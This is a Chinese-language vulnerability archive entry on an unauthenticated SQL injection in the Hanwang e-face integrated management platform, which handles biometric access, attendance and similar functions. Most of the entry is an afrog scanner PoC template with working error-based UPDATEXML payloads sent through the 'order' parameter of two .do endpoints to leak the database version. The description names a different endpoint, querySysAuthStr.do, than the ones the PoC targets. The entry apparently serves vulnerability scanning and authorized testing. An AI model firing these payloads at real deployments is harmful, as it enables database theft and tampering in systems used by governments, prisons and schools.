---
title: 'hanwang-ediantong-sqli: 汉王e脸通综合管理平台SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 汉王
product: 汉王e脸通综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hanwang-ediantong-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Bt03Pg_X7zgHKEqEZiSa-3qy4hJtMdjJo96CBKwmm_gQZvtiq8fapBDk2aTjpZvej8TZJhutGDQAvE_oUqjVFDCx_gfuBwyxrEpYIQTFw-YQe6iFp_VFLO_rKTqln91Dgg
references:
- https://blog.csdn.net/murphysec/article/details/149058449
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%B1%89%E7%8E%8B%E4%BA%BA%E8%84%B8%E8%80%83%E5%8B%A4%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20Check%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1917125480136097794
- https://github.com/bigblackhat/oFx/blob/main/docs/CHANGELOG.md
---

# hanwang-ediantong-sqli: 汉王e脸通综合管理平台SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bt03Pg_X7zgHKEqEZiSa-3qy4hJtMdjJo96CBKwmm_gQZvtiq8fapBDk2aTjpZvej8TZJhutGDQAvE_oUqjVFDCx_gfuBwyxrEpYIQTFw-YQe6iFp_VFLO_rKTqln91Dgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：汉王e脸通综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

汉王e脸通综合管理平台是汉王公司研发的一款基于生物识别技术的智慧园区管理软件，集成了考勤管理、门禁管理、访客管理、巡更管理、消费管理、车控管理、梯控管理、人事管理等多个模块，广泛应用于政府、企业、监狱、学校、智慧社区等多个领域，实现无接触式快速通行，提升管理效率和安全性。其管理平台的 querySysAuthStr.do 接口存在 SQL注入漏洞。攻击者可在无需认证的情况下，通过构造恶意请求参数注入恶意 SQL 语句，导致数据库信息泄露、数据篡改甚至系统权限提升，影响系统数据安全和完整性

## PoC

```yaml
id: hanwang-ediantong-sqli

info:
  name: 汉王e脸通综合管理平台SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    汉王e脸通综合管理平台是汉王公司研发的一款基于生物识别技术的智慧园区管理软件，集成了考勤管理、门禁管理、访客管理、巡更管理、消费管理、车控管理、梯控管理、人事管理等多个模块，广泛应用于政府、企业、监狱、学校、智慧社区等多个领域，实现无接触式快速通行，提升管理效率和安全性。其管理平台的 querySysAuthStr.do 接口存在 SQL注入漏洞。攻击者可在无需认证的情况下，通过构造恶意请求参数注入恶意 SQL 语句，导致数据库信息泄露、数据篡改甚至系统权限提升，影响系统数据安全和完整性
  reference:
    - https://cn-sec.com/archives/4363287.html
  tags: hanwang,sqli
  created: 2025/08/13

rules:
  r0:
    request:
      method: GET
      path: /manage/authMultiplePeople/queryManyPeopleGroupList.do?recoToken=67mds2pxXQb&page=1&pageSize=10&order=(UPDATEXML(2920,CONCAT(0x7e,@@version,0x7e,(SELECT+(ELT(123=123,1)))),8357))
    expression: |
      response.status == 200 && response.body.bcontains(b"XPATH syntax error:") && response.body.bcontains(b'success')
  r1:
    request:
      method: GET
      path: /manage/authMultiplePeople/getGroupEmployee.do?recoToken=67mds2pxXQb&page=1&pageSize=10&groupId=1&order=(UPDATEXML(2920,CONCAT(0x7e,@@version,0x7e,(SELECT+(ELT(123=123,1)))),8357))
    expression: |
      response.status == 200 && response.body.bcontains(b'success')  && response.body.bcontains(b"XPATH syntax error:")

expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_hanwang-ediantong-sqli-汉王e脸通综合管理平台sql注入漏洞.yaml`](../../pocs/2025/2025_hanwang-ediantong-sqli-汉王e脸通综合管理平台sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hanwang-ediantong-sqli.yaml
- https://blog.csdn.net/murphysec/article/details/149058449
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%B1%89%E7%8E%8B%E4%BA%BA%E8%84%B8%E8%80%83%E5%8B%A4%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20Check%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1917125480136097794
- https://github.com/bigblackhat/oFx/blob/main/docs/CHANGELOG.md
